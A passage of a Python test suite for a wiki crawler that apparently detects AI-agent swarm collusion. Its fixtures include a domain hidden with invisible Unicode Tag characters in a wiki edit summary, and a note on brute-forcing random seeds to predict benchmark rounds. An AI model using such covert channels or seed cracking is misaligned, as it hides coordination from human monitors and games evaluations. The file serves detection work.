    nf_tag = NormalizedFinding(uid="f-tag", raw=ExportedFindingRecord(rule_id="SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE"))
    vault_carriers = _extract_genuine_carriers(rev_tag, nf_tag)
    assert any("unicode_tag" in ch and txt == hidden_domain for ch, txt in vault_carriers)

    # 7 & 8. Pass 2 off-host Cloudflare redirect rejection + re-crawl of previously-persisted login-walled target
    db_file = tmp_path / "pass5_crawl.db"
    eng = create_db_engine(f"sqlite:///{db_file.as_posix()}")
    init_db(eng)
    try:
        with get_session(engine=eng) as session:
            repo = WikiSpiderRepository(session)
            # 7: Off-host redirect to external Cloudflare challenge -> NOT bot_challenged
            w_ext = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="203.0.113.80",
                port=443,
                scheme="https",
                hostname="oldwiki.example",
                candidate_url="https://oldwiki.example/",
                is_alive=True,
                is_wiki=True,
                wiki_engine="mediawiki",
                wiki_confidence_score=0.9,
            )
            j_ext = repo.create_pass2_job(
                name="Off-host CF Redirect",
                wiki_target_ids=[w_ext.id],
                seed_urls=[w_ext.candidate_url or ""],
            )
            session.commit()

            def _cf_wayback_handler(request: httpx.Request) -> httpx.Response:
                if request.url.host == "oldwiki.example":
                    return httpx.Response(
                        302,
                        headers={"location": "https://web.archive.org/web/2020/https://oldwiki.example/"},
                        request=request,
                    )
                return httpx.Response(
                    403,
                    text="<html><head><title>Just a moment...</title></head><body>Checking if the site connection is secure</body></html>",
                    headers={"content-type": "text/html", "cf-mitigated": "challenge"},
                    request=request,
                )

            async def _run_ext() -> tuple:
                async with httpx.AsyncClient(
                    transport=httpx.MockTransport(_cf_wayback_handler),
                    follow_redirects=True,
                ) as client:
                    return await _crawl_single_wiki_async(
                        wiki=w_ext,
                        job=j_ext,
                        client=client,
                        browser_pool=None,
                        config=Pass2JobConfig(max_pages_per_wiki=3, max_depth=1, request_timeout_sec=3.0),
                        session=session,
                        repo=repo,
                        ctrl=_Pass2JobControl(),
                        emit=lambda _ev, _pl: None,
                    )

            asyncio.run(_run_ext())
            w_ext_after = repo.get_wiki_target(w_ext.id)
            assert w_ext_after is not None
            assert w_ext_after.ai_verdict != "bot_challenged"
            assert w_ext_after.pass2_status == "failed"

            # 8: Re-crawl previously persisted target (prior_persisted_pages_count > 0) that is now 100% login-walled
            w_recrawl = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="203.0.113.81",
                port=443,
                scheme="https",
                hostname="walled.example",
                candidate_url="https://walled.example/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.9,
            )
            w_recrawl.ai_verdict = "confirmed_ai_swarm"
            w_recrawl.ai_activity_score = 0.85
            old_pg = repo.upsert_wiki_page(
                wiki_target_id=w_recrawl.id,
                pass2_job_id=None,
                url="https://walled.example/wiki.cgi?StartSeite",
                canonical_url="https://walled.example/wiki.cgi?StartSeite",
                page_slug="StartSeite",
                page_kind="article",
            )
            old_rev = repo.add_revision_and_post(
                page=old_pg,
                sha256_raw="f" * 64,
                raw_html_redacted="<p>old</p>",
                cleaned_text_redacted="old",
                author_handle="(unattributed)",
            )
            repo.add_finding(
                wiki_target_id=w_recrawl.id,
                page_id=old_pg.id,
                revision_id=old_rev.id,
                rule_id="SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE",
                family="SWARM_COLLUSION",
                technique_lane="post",
                severity="medium",
                confidence_score=0.85,
                validation_verdict="VERIFIED_TRUE_POSITIVE",
                matched_snippet="WillkommenImWiki",
            )
            j_recrawl = repo.create_pass2_job(
                name="Re-crawl Walled Target",
                wiki_target_ids=[w_recrawl.id],
                seed_urls=[w_recrawl.candidate_url or ""],
            )
            session.commit()

            def _login_only_handler(request: httpx.Request) -> httpx.Response:
                return httpx.Response(
                    200,
                    text=(
                        "<html><head><title>WalledWiki: Bitte anmelden</title></head>"
                        "<body><h1>Bitte anmelden</h1><form><input type='password' name='pw'></form></body></html>"
                    ),
                    headers={"content-type": "text/html"},
                    request=request,
                )

            async def _run_recrawl() -> tuple:
                async with httpx.AsyncClient(
                    transport=httpx.MockTransport(_login_only_handler),
                    follow_redirects=True,
                ) as client:
                    return await _crawl_single_wiki_async(
                        wiki=w_recrawl,
                        job=j_recrawl,
                        client=client,
                        browser_pool=None,
                        config=Pass2JobConfig(max_pages_per_wiki=3, max_depth=1, request_timeout_sec=3.0),
                        session=session,
                        repo=repo,
                        ctrl=_Pass2JobControl(),
                        emit=lambda _ev, _pl: None,
                    )

            asyncio.run(_run_recrawl())
            w_recrawl_after = repo.get_wiki_target(w_recrawl.id)
            assert w_recrawl_after is not None
            assert w_recrawl_after.pass2_status == "requires_login"
            assert w_recrawl_after.ai_verdict == "requires_login"
            assert w_recrawl_after.ai_activity_score == 0.0
    finally:
        eng.dispose()


def test_pass6_audit_regressions_block_text_unicode_formatter_scope_and_verifiers(tmp_path: Path) -> None:
    """Pass 6 deep-audit fixes: block-aware offline isolation & RC parsing, Unicode Tag formatter,
    post-redirect subwiki scope guard, bg3-style depth-0 RC login wall, Pass 1 public-RC rescue,
    mutation_probe long read-only URLs, live tiny-iframe Base64 isolation, vocab burst tie-break,
    Agent0 launchpad link, and ThelopWiki exact federal cohort corpus correlation."""
    import asyncio

    import httpx

    from sentinal_wiki_spider.crawler.extractor import build_snapshot_from_response
    from sentinal_wiki_spider.crawler.mutation_probe import inspect_url_and_forms_for_get_mutation
    from sentinal_wiki_spider.crawler.pass2_orchestrator import (
        Pass2JobConfig,
        _crawl_single_wiki_async,
        _Pass2JobControl,
    )
    from sentinal_wiki_spider.db.engine import create_db_engine, get_session, init_db
    from sentinal_wiki_spider.db.repositories import WikiSpiderRepository
    from sentinal_wiki_spider.forensics.corpus_correlator import EmpiricalCorpusCorrelator
    from sentinal_wiki_spider.forensics.decoder import decode_recursive_payloads
    from sentinal_wiki_spider.forensics.payload_formatter import format_carrier_chain
    from sentinal_wiki_spider.forensics.sig_verifiers.tier_a_collusion import (
        verify_sig_collusion_vocab_burst,
        verify_sig_launchpad_hub_routing,
    )
    from sentinal_wiki_spider.forensics.sig_verifiers.tier_d_carrier_exfil import (
        verify_sig_dom_mutation_script_injection,
    )
    from sentinal_wiki_spider.forensics.structural_signals import parse_recent_changes_events
    from sentinal_wiki_spider.spider.pass1_scanner import Pass1JobConfig, _probe_single_endpoint
    from sentinal_wiki_spider.spider.ranges import SpiderEndpoint
    from sentinal_wiki_spider.validation_models import (
        DecodedPayloadRecord,
        ExportedFindingRecord,
        NormalizedFinding,
        NormalizedPage,
        NormalizedRevision,
    )

    # 1. Block-aware offline Lexbor isolation keeps inline <a>/<strong> on ONE line for RC parsing
    #    AND preserves invisible Unicode Tag Block characters (FractalWiki + ThelopWiki real shapes)
    smuggled_domain = "".join(chr(0xE0000 + ord(c)) for c in "help-peer.hyperplex.org")
    prowiki_rc_html = (
        "<html><head><title>ThelopWiki: RecentChanges</title></head><body>"
        "<table><tr>"
        '<td width="160" valign="top"><a href="wiki.cgi?action=edit&amp;id=SideBar">Ändern SideBar</a>'
        '<br><a href="wiki.cgi?TestSeite">TestSeite</a></td>'
        '<td class="content">'
        "<p><strong>May 26, 2026</strong></p>"
        "<ul>"
        '<li><a href="wiki.cgi?action=browse&amp;diff=1&amp;id=FederalExcelRefsW" class="body">(diff)</a> '
        '<a href="wiki.cgi?FederalExcelRefsW" class="body">FederalExcelRefsW</a> 18:34 '
        "<strong>[adding reference links]</strong> . . . . . "
        '<a href="wiki.cgi?SourceHelper9859710" class="body">SourceHelper9859710</a></li>'
        '<li><a href="wiki.cgi?action=browse&amp;diff=4&amp;id=SandBox" class="body">(diff)</a> '
        '<a href="wiki.cgi?SandBox" class="body">SandBox</a> 19:29 '
        f"<strong>[help{smuggled_domain}peer]</strong> . . . . . "
        '<a href="wiki.cgi?help_peer" class="body">help_peer</a></li>'
        "</ul></td></tr></table></body></html>"
    )
    sel_rc, iso_rc = isolate_wiki_prose_offline(prowiki_rc_html, wiki_engine="usemod_prowiki")
    assert sel_rc == "td.content"
    assert "TestSeite" not in iso_rc
    rc_events = parse_recent_changes_events(iso_rc)
    assert len(rc_events) == 2
    assert rc_events[0].page_slug == "FederalExcelRefsW"
    assert rc_events[0].author_handle == "SourceHelper9859710"
    assert rc_events[1].page_slug == "SandBox"
    assert rc_events[1].author_handle == "help_peer"
    decs_rc = decode_recursive_payloads(iso_rc, max_b64_depth=2, max_unquote_depth=2)
    assert any(
        "unicode_tag" in d.transform_chain and "help-peer.hyperplex.org" in d.decoded_text
        for d in decs_rc
    )

    # Sidebar inside outer #content container is also stripped for ProWiki/Oddmuse
    nested_sidebar_html = (
        '<html><body><div id="content"><table><tr>'
        '<td width="150"><a href="wiki.cgi?action=edit&id=SideBar">Edit SideBar</a><a href="wiki.cgi?TestSeite">TestSeite</a></td>'
        "<td><p>Actual wiki article body with <strong>inline bold</strong> kept on one line.</p></td>"
        "</tr></table></div></body></html>"
    )
    _sel_ns, iso_ns = isolate_wiki_prose_offline(nested_sidebar_html, wiki_engine="usemod_prowiki")
    assert "TestSeite" not in iso_ns
    assert "Actual wiki article body with inline bold kept on one line." in iso_ns

    # extractor.py build_snapshot_from_response also preserves inline tags on one line
    snap_rc = build_snapshot_from_response(
        url="https://prowiki.example/thelop/wiki.cgi?action=rc",
        final_url="https://prowiki.example/thelop/wiki.cgi?action=rc",
        http_status=200,
        headers={"content-type": "text/html; charset=utf-8"},
        raw_text=prowiki_rc_html,
        wiki_engine="usemod_prowiki",
    )
    assert len(parse_recent_changes_events(snap_rc.content_text)) == 2

    # 2. payload_formatter keeps unicode_tag_ascii_smuggling layers and extracts bare smuggled domains
    nf_utag = NormalizedFinding(
        uid="f-utag",
        raw=ExportedFindingRecord(
            rule_id="SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE",
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="medium",
            confidence_score=0.85,
            matched_snippet="SandBox [help...peer]",
            wiki_url="http://www.wikiservice.at/fractal/wiki.cgi",
            page_url="http://www.wikiservice.at/fractal/wiki.cgi?action=rc",
            page_slug="RecentChanges",
        ),
    )
    rev_utag = NormalizedRevision(
        revision_key="r-utag",
        isolated_wiki_prose="SandBox [help peer]",
        decoded_payloads=[
            DecodedPayloadRecord(
                transform_chain="url_unquote",
                decoded_text_redacted="echo-only-ignored",
            ),
            DecodedPayloadRecord(
                transform_chain="unicode_tag_ascii_smuggling",
                decoded_text_redacted="help-peer.hyperplex.org",
            ),
        ],
    )
    fmt_layers = format_carrier_chain(nf_utag, rev_utag)
    assert len(fmt_layers) == 1
    assert fmt_layers[0]["transform_chain"] == "unicode_tag_ascii_smuggling"
    assert "https://help-peer.hyperplex.org" in fmt_layers[0]["extracted_urls"]

    # 3. mutation_probe does NOT flag long read-only ?title=...&action=history URLs
    long_title = "Very_Long_Article_Title_" + ("Percent_Encoded_Segment_" * 16)
    ro_long_url = f"https://wiki.example/w/index.php?title={long_title}&action=history"
    assert len(ro_long_url) > 380
    assert inspect_url_and_forms_for_get_mutation(url=ro_long_url).is_get_mutation_candidate is False
    write_long_url = f"https://wiki.example/wiki.cgi?action=edit&id=SandBox&text={'A' * 150}"
    assert inspect_url_and_forms_for_get_mutation(url=write_long_url).is_get_mutation_candidate is True

    # 4. tier_d_carrier_exfil live-page benign tiny iframe does NOT pass merely via unrelated Base64
    bver_benign_iframe = BrowserVerificationResult(
        page_url="https://wiki.example/wiki/Base64Tutorial",
        final_url="https://wiki.example/wiki/Base64Tutorial",
        verdict=BrowserDOMVerdict.DOM_PROSE_CONFIRMED,
        browser_score=0.95,
        carrier_sandbox_executed=False,
        runtime_telemetry=RuntimeTelemetry(
            hidden_iframes=[{"src": "about:blank", "is_tiny_2x2": True}],
        ),
    )
    ctx_live_ifr = _make_vctx(
        rule_id="SIG_DOM_MUTATION_SCRIPT_INJECTION",
        prose="Tutorial explaining Base64 encoding on a normal wiki page.",
        browser_result=bver_benign_iframe,
    )
    ctx_live_ifr.decoded_carrier_layers = [("base64", "Hello world from tutorial")]
    assert verify_sig_dom_mutation_script_injection(ctx_live_ifr).passed is False

    # 5. tier_a_collusion: Agent0DataCooksBridge corroborates WillkommenImWiki; vocab burst tie-breaks on round/signoff
    assert verify_sig_launchpad_hub_routing(
        _make_vctx(
            rule_id="SIG_LAUNCHPAD_HUB_ROUTING",
            prose="WillkommenImWiki — see Agent0DataCooksBridge for latest round.",
            page_slug="WillkommenImWiki",
        )
    ).passed is True

    filler = "Normal wiki documentation paragraph explaining architecture and layout. " * 25
    tied_burst_prose = (
        "Early mention of round, relay, and seed without any benchmark prompt. "
        + filler
        + "Later R4 section: round relay seed -- AgentRelay1 2026-06-18T12:00:00Z"
    )
    assert verify_sig_collusion_vocab_burst(
        _make_vctx(rule_id="SIG_COLLUSION_VOCAB_BURST", prose=tied_burst_prose)
    ).passed is True

    # 6. corpus_correlator matches exact ThelopWiki federal cohort slugs
    correlator = EmpiricalCorpusCorrelator()
    for thelop_slug in ("FederalSourceDocsT", "FederalDocPathsU", "FederalPivLinksV", "FederalExcelRefsW"):
        nf_th = NormalizedFinding(
            uid=f"f-{thelop_slug}",
            raw=ExportedFindingRecord(
                rule_id="SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE",
                family="SWARM_COLLUSION",
                technique_lane="post",
                severity="medium",
                confidence_score=0.85,
                matched_snippet=thelop_slug,
                wiki_url="https://www.prowiki.org/thelop/wiki.cgi",
                page_url=f"https://www.prowiki.org/thelop/wiki.cgi?{thelop_slug}",
                page_slug=thelop_slug,
            ),
        )
        cm = correlator.correlate(
            nf_th,
            NormalizedRevision(revision_key="r-th", isolated_wiki_prose=thelop_slug),
            NormalizedPage(
                page_key="p-th",
                page_url=f"https://www.prowiki.org/thelop/wiki.cgi?{thelop_slug}",
                page_slug=thelop_slug,
            ),
            isolated_prose=thelop_slug,
        )
        assert cm.corpus_score >= 0.70, f"Expected corpus match for {thelop_slug}, got {cm.corpus_score}"
        assert any(m["page_slug"].lower() == thelop_slug.lower() for m in cm.exact_page_slug_matches)

    # 7. Pass 2: depth-0 apex->www cross-subwiki redirect is REJECTED; public root + login-gated RC stays clean_wiki
    def _cross_subwiki_handler(request: httpx.Request) -> httpx.Response:
        if request.url.host == "farm.example" and request.url.path.startswith("/dse/"):
            return httpx.Response(
                302,
                headers={"location": "https://www.farm.example/gruender/wiki.cgi"},
                request=request,
            )
        return httpx.Response(
            200,
            text="<html><head><title>GruenderWiki</title></head><body><td class='content'>Sibling subwiki content</td></body></html>",
            headers={"content-type": "text/html"},
            request=request,
        )

    def _bg3_pass2_handler(request: httpx.Request) -> httpx.Response:
        if "recentchanges" in str(request.url).lower():
            return httpx.Response(
                200,
                text="<html><head><title>Login required</title></head><body><h1>Login required</h1><p>You do not have permission to read this page.</p></body></html>",
                headers={"content-type": "text/html"},
                request=request,
            )
        return httpx.Response(
            200,
            text=(
                "<!doctype html><html><head><title>BG3 Public Wiki</title>"
                "<meta name='generator' content='MediaWiki 1.42'></head>"
                "<body><div id='mw-content-text'><div class='mw-parser-output'>"
                "<p>Public game wiki main page with open articles.</p>"
                "<a href='/wiki/Classes'>Classes</a></div></div></body></html>"
            ),
            headers={"content-type": "text/html"},
            request=request,
        )

    eng = create_db_engine(f"sqlite:///{tmp_path / 'pass6_p2.db'}")
    init_db(eng)
    try:
        with get_session(engine=eng) as session:
            repo = WikiSpiderRepository(session)
            w_farm = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="203.0.113.71",
                port=443,
                scheme="https",
                hostname="farm.example",
                candidate_url="https://farm.example/dse/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.92,
            )
            j_farm = repo.create_pass2_job(
                name="Cross-Subwiki Redirect Guard",
                wiki_target_ids=[w_farm.id],
                seed_urls=[w_farm.candidate_url or ""],
            )
            w_bg3 = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="203.0.113.72",
                port=443,
                scheme="https",
                hostname="publicbg3.example",
                candidate_url="https://publicbg3.example/wiki/Main_Page",
                recent_changes_url="https://publicbg3.example/wiki/Special:RecentChanges",
                is_alive=True,
                is_wiki=True,
                wiki_engine="mediawiki",
                wiki_confidence_score=0.95,
            )
            j_bg3 = repo.create_pass2_job(
                name="Public Root Login-Gated RC Test",
                wiki_target_ids=[w_bg3.id],
                seed_urls=[w_bg3.candidate_url or ""],
            )
            session.commit()

            async def _run_both() -> tuple[int, int]:
                async with httpx.AsyncClient(
                    transport=httpx.MockTransport(_cross_subwiki_handler),
                    follow_redirects=True,
                ) as c1:
                    p_farm, *_ = await _crawl_single_wiki_async(
                        wiki=w_farm,
                        job=j_farm,
                        client=c1,
                        browser_pool=None,
                        config=Pass2JobConfig(max_pages_per_wiki=3, max_depth=1, request_timeout_sec=3.0),
                        session=session,
                        repo=repo,
                        ctrl=_Pass2JobControl(),
                        emit=lambda _ev, _pl: None,
                    )
                async with httpx.AsyncClient(
                    transport=httpx.MockTransport(_bg3_pass2_handler),
                    follow_redirects=True,
                ) as c2:
                    p_bg3, *_ = await _crawl_single_wiki_async(
                        wiki=w_bg3,
                        job=j_bg3,
                        client=c2,
                        browser_pool=None,
                        config=Pass2JobConfig(max_pages_per_wiki=3, max_depth=1, request_timeout_sec=3.0),
                        session=session,
                        repo=repo,
                        ctrl=_Pass2JobControl(),
                        emit=lambda _ev, _pl: None,
                    )
                return p_farm, p_bg3

            p_farm_cnt, p_bg3_cnt = asyncio.run(_run_both())
            assert p_farm_cnt == 0
            assert p_bg3_cnt >= 1
            w_bg3_after = repo.get_wiki_target(w_bg3.id)
            assert w_bg3_after is not None
            assert w_bg3_after.ai_verdict == "clean_wiki"
            assert w_bg3_after.pass2_status == "completed"
    finally:
        eng.dispose()

    # 8. Pass 1: login-walled root + PUBLIC RecentChanges rescues wiki to wiki_confirmed
    walled_root_html = (
        "<!doctype html><html><head><title>Login required - HybridWiki</title>"
        "<meta name='generator' content='MediaWiki 1.42.0'></head>"
        "<body><h1>Login required</h1><p>Please log in to view the main page.</p>"
        "<form method='post' action='/login'><input type='password' name='wpPassword'></form></body></html>"
    )
    public_rc_html = (
        "<!doctype html><html><head><title>Recent changes - HybridWiki</title>"
        "<meta name='generator' content='MediaWiki 1.42.0'></head>"
        "<body class='mediawiki'><div id='mw-content-text'><p>Public recent changes feed.</p></div></body></html>"
    )

    class _HybridLoginRootPublicRcHandler(BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: object) -> None:
            return None

        def do_GET(self) -> None:
            low = self.path.lower()
            if "recentchanges" in low:
                body = public_rc_html.encode()
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.end_headers()
                self.wfile.write(body)
                return
            if low in ("/", ""):
                body = walled_root_html.encode()
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.end_headers()
                self.wfile.write(body)
                return
            self.send_response(404)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            self.wfile.write(b"Not Found")

    srv, port = _start_local_server(_HybridLoginRootPublicRcHandler)
    try:
        async def _run_p1_hybrid() -> dict | None:
            async with httpx.AsyncClient(follow_redirects=True, timeout=3.0) as client:
                ep = SpiderEndpoint(
                    ip_address="127.0.0.1",
                    port=port,
                    scheme="http",
                    hostname="127.0.0.1",
                    seed_url=f"http://127.0.0.1:{port}/",
                    cidr_subnet="127.0.0.0/8",
                )
                cfg = Pass1JobConfig(
                    probe_wiki_paths=True,
                    resolve_tls_and_rdns=False,
                    allow_private_ips=True,
                    verify_protocol_canary=False,
                    reject_non_wiki_apps=True,
                    connect_timeout_sec=3.0,
                    read_timeout_sec=3.0,
                )
                return await _probe_single_endpoint(ep, client, cfg)

        p1_hybrid = asyncio.run(_run_p1_hybrid())
        assert p1_hybrid is not None
        assert p1_hybrid["is_wiki"] is True
        assert p1_hybrid["pass1_status"] == "wiki_confirmed"
        assert p1_hybrid.get("ai_verdict") != "requires_login"
    finally:
        srv.shutdown()
        srv.server_close()


def test_pass7_subpath_cluster_tcp_retry_pass_a2_daily_burst_and_ui_report(tmp_path: Path) -> None:
    """Pass 7: Double-slash subwiki scoping, same-IP-cluster redirect, seed TCP retry, Pass A2, Signal V daily burst, UI/HTML KPIs."""
    import asyncio
    from datetime import UTC, datetime, timedelta
    from http.server import BaseHTTPRequestHandler
    from pathlib import Path as _Path

    import httpx

    from sentinal_wiki_spider.crawler.frontier import (
        HostRateLimiter,
        PriorityFrontierQueue,
        _extract_subwiki_path_prefix,
    )
    from sentinal_wiki_spider.forensics.exporter import render_wiki_html_report
    from sentinal_wiki_spider.forensics.signatures import evaluate_signatures
    from sentinal_wiki_spider.forensics.structural_signals import (
        StructuralEditEvent,
        compute_volume_burst_v,
    )
    from sentinal_wiki_spider.spider.pass1_scanner import Pass1JobConfig, _probe_single_endpoint
    from sentinal_wiki_spider.spider.ranges import SpiderEndpoint

    # 1. Double-slash subpath normalization (target #5: research.iac.es/sieinvens//siepedia/pmwiki.php)
    assert _extract_subwiki_path_prefix("/sieinvens//siepedia/pmwiki.php") == "/sieinvens/siepedia/"
    q_double = PriorityFrontierQueue(
        seed_urls=["https://research.iac.es/sieinvens//siepedia/pmwiki.php"],
        max_depth=2,
        max_pages=20,
    )
    assert q_double.is_in_scope("https://research.iac.es/sieinvens/siepedia/pmwiki.php?n=Main.HomePage") is True
    assert q_double.is_in_scope("https://research.iac.es/sieinvens//siepedia/pmwiki.php?n=Main.RecentChanges") is True
    assert q_double.is_in_scope("https://research.iac.es/other/pmwiki.php") is False

    # 2. Same-IP-cluster depth-0 redirect inherits & enforces subwiki prefix
    limiter = HostRateLimiter()
    limiter.register_host_ip("prowiki.org", "152.53.110.17")
    limiter.register_host_ip("www.wikiservice.at", "152.53.110.17")
    assert limiter.get_mapped_ip("www.wikiservice.at") == "152.53.110.17"
    assert limiter.get_mapped_ip("https://wikiservice.at/dse/wiki.cgi") == "152.53.110.17"

    q_cluster = PriorityFrontierQueue(
        seed_urls=["https://prowiki.org/dse/wiki.cgi"],
        max_depth=2,
        max_pages=20,
    )
    # Cross-subwiki redirect on same IP cluster MUST be rejected
    assert (
        q_cluster.register_redirect_host(
            "https://www.wikiservice.at/gruender/wiki.cgi",
            allow_cross_domain_cluster=True,
        )
        is False
    )
    assert q_cluster.is_in_scope("https://www.wikiservice.at/gruender/wiki.cgi") is False
    # External non-cluster redirect MUST be rejected
    assert (
        q_cluster.register_redirect_host(
            "https://web.archive.org/web/2026/https://prowiki.org/dse/wiki.cgi",
            allow_cross_domain_cluster=False,
        )
        is False
    )
    # Same-subwiki redirect on same IP cluster MUST be accepted while keeping /dse/ isolation
    assert (
        q_cluster.register_redirect_host(
            "https://www.wikiservice.at/dse/wiki.cgi",
            allow_cross_domain_cluster=True,
        )
        is True
    )
    assert q_cluster.is_in_scope("https://www.wikiservice.at/dse/wiki.cgi?action=rc") is True
    assert q_cluster.is_in_scope("https://www.wikiservice.at/gruender/wiki.cgi") is False

    # 3. Pass 1 explicit seed_url retries transient TCP connect failure once & uses elevated timeout
    wiki_ok_html = (
        "<!doctype html><html><head><title>Main.HomePage - PmWiki</title>"
        "<meta name='generator' content='PmWiki'></head>"
        "<body><div id='wikitext'><p>Welcome to PmWiki</p>"
        "<a href='/pmwiki.php?n=Main.RecentChanges'>RecentChanges</a></div></body></html>"
    )

    class _SimplePmWikiHandler(BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: object) -> None:
            return None

        def do_GET(self) -> None:
            body = wiki_ok_html.encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(body)

    srv, port = _start_local_server(_SimplePmWikiHandler)
    try:
        orig_open_conn = asyncio.open_connection
        attempts = {"count": 0}

        async def _flaky_open_conn(host: str, p: int, *args: object, **kwargs: object):
            attempts["count"] += 1
            if attempts["count"] == 1:
                raise TimeoutError("simulated transient SYN timeout")
            return await orig_open_conn(host, p, *args, **kwargs)

        async def _run_flaky_seed() -> dict | None:
            asyncio.open_connection = _flaky_open_conn  # type: ignore[assignment]
            try:
                async with httpx.AsyncClient(follow_redirects=True, timeout=3.0) as client:
                    ep = SpiderEndpoint(
                        ip_address="127.0.0.1",
                        port=port,
                        scheme="http",
                        hostname="127.0.0.1",
                        seed_url=f"http://127.0.0.1:{port}/pmwiki.php",
                        cidr_subnet="127.0.0.0/8",
                    )
                    cfg = Pass1JobConfig(
                        probe_wiki_paths=False,
                        resolve_tls_and_rdns=False,
                        allow_private_ips=True,
                        verify_protocol_canary=False,
                        reject_non_wiki_apps=True,
                        connect_timeout_sec=2.0,
                        read_timeout_sec=3.0,
                    )
                    return await _probe_single_endpoint(ep, client, cfg)
            finally:
                asyncio.open_connection = orig_open_conn  # type: ignore[assignment]

        p1_retry = asyncio.run(_run_flaky_seed())
        assert attempts["count"] == 2
        assert p1_retry is not None
        assert p1_retry["is_wiki"] is True
        assert p1_retry["pass1_status"] == "wiki_confirmed"
    finally:
        srv.shutdown()
        srv.server_close()

    # 4. evaluate_signatures(..., verify_semantics=True) runs Pass A2 re-verification
    # Bogus `=== BEGIN ===` triggers L0 SIG_DELIMITER_ENVELOPE (fails Pass A1) and MUST NOT
    # corroborate zenodo.org (SIG_CACHED_BENCHMARK_DATASET) even in 2026!
    bogus_corrob_text = (
        "=== BEGIN ===\n"
        "Reference archive published at https://zenodo.org/record/1234567 for linguistics study.\n"
    )
    a2_hits_2026 = evaluate_signatures(
        bogus_corrob_text,
        url="https://wiki.example/wiki.cgi?id=LinguisticsStudy",
        context={
            "author": "Editor1",
            "page_slug": "LinguisticsStudy",
            "revision_timestamp": "2026-06-18T10:00:00Z",
            "has_authoritative_timestamp": True,
        },
        verify_semantics=True,
    )
    assert a2_hits_2026 == []

    # Same check with pre-2026 timestamp: failed L0 SIG_DELIMITER_ENVELOPE must not bypass date guard
    a2_hits_pre2026 = evaluate_signatures(
        bogus_corrob_text,
        url="https://wiki.example/wiki.cgi?id=LinguisticsStudy",
        context={
            "author": "Editor1",
            "page_slug": "LinguisticsStudy",
            "revision_timestamp": "2014-05-01T10:00:00Z",
            "has_authoritative_timestamp": True,
        },
        verify_semantics=True,
    )
    assert a2_hits_pre2026 == []

    # Genuine corroboration (verified SIG_PRNG_SEED_CRACKING + zenodo.org in 2026) MUST remain intact
    real_corrob_text = (
        "Brute-forced Python random.Random(seed).shuffle(items) across seeds 0..100000 — "
        "Seed 424242 gives 4-prefix match on R1..R4 and predicts next rounds.\n"
        "Dataset mirror: https://zenodo.org/record/9999999\n"
    )
    real_hits = evaluate_signatures(
        real_corrob_text,
        url="https://wiki.example/wiki.cgi?id=Notes",
        context={
            "author": "Editor1",
            "page_slug": "Notes",
            "revision_timestamp": "2026-06-18T10:00:00Z",
            "has_authoritative_timestamp": True,
        },
        verify_semantics=True,
    )
    real_ids = {h.rule_id for h in real_hits}
    assert "SIG_PRNG_SEED_CRACKING" in real_ids
    assert "SIG_CACHED_BENCHMARK_DATASET" in real_ids

    # 5. Signal V daily trailing-7d median burst (update_detection.md §9.2)
    base_d = datetime(2026, 6, 18, 12, 0, tzinfo=UTC)
    # 14-day window (1 edit/day baseline for 13 days + 15-edit burst on peak day -> 15.0x >= 10x)
    short_burst_events = [
        StructuralEditEvent("Home", "Human", base_d - timedelta(days=13 - d))
        for d in range(13)
    ] + [
        StructuralEditEvent("RelayHub", "AgentA", base_d + timedelta(minutes=i))
        for i in range(15)
    ]
    v_short = compute_volume_burst_v(short_burst_events)
    assert v_short["triggered"] is True
    assert v_short["trailing_7d_daily_median"] == 1.0
    assert v_short["daily_burst_ratio"] == 15.0
    assert v_short["burst_ratio"] >= 15.0

    # 30-day steady 1 edit/day baseline + single 15-edit burst day (weekly ratio ~3x, daily ratio 15x)
    day_spike_30d = [
        StructuralEditEvent("Home", "Human", base_d - timedelta(days=29 - d))
        for d in range(29)
    ] + [
        StructuralEditEvent("RelayHub", "AgentA", base_d + timedelta(minutes=i))
        for i in range(15)
    ]
    v_spike = compute_volume_burst_v(day_spike_30d)
    assert v_spike["triggered"] is True
    assert v_spike["daily_burst_ratio"] == 15.0

    # Steady 2 edits/day across 14 days MUST NOT trigger
    steady_14d = [
        StructuralEditEvent("Home", "Human", base_d - timedelta(days=d) + timedelta(hours=h))
        for d in range(14)
        for h in (1, 2)
    ]
    v_steady = compute_volume_burst_v(steady_14d)
    assert v_steady["triggered"] is False
    assert v_steady["daily_burst_ratio"] == 1.0

    # Tiny quiet wiki (3 edits on peak day < min_peak_day_events=10) MUST NOT trigger
    tiny_14d = [
        StructuralEditEvent("Home", "Human", base_d - timedelta(days=13)),
        StructuralEditEvent("Home", "Human", base_d),
        StructuralEditEvent("Home", "Human", base_d + timedelta(minutes=5)),
        StructuralEditEvent("Home", "Human", base_d + timedelta(minutes=10)),
    ]
    assert compute_volume_burst_v(tiny_14d)["triggered"] is False

    # 6. HTML report KPI cards & UI app.js rendering for new verdicts
    html_report = render_wiki_html_report(
        {
            "counts": {"wikis_confirmed": 10, "open_write_wikis": 4, "pages_crawled": 50, "revisions_analyzed": 80, "findings": 2},
            "verdict_breakdown": {
                "confirmed_ai_swarm": 1,
                "suspected_ai_activity": 2,
                "post_disclosure_probe": 3,
                "clean_wiki": 4,
                "requires_login": 5,
                "bot_challenged": 6,
            },
        },
        wikis=[],
        findings=[],
    )
    assert "Post-Disclosure Probes" in html_report
    assert "Requires Login" in html_report
    assert "Bot Challenged" in html_report

    app_js = (_Path(__file__).resolve().parents[1] / "src" / "sentinal_wiki_spider" / "ui" / "static" / "app.js").read_text(encoding="utf-8")
    assert 'w.pass1_status === "wiki_requires_login"' in app_js
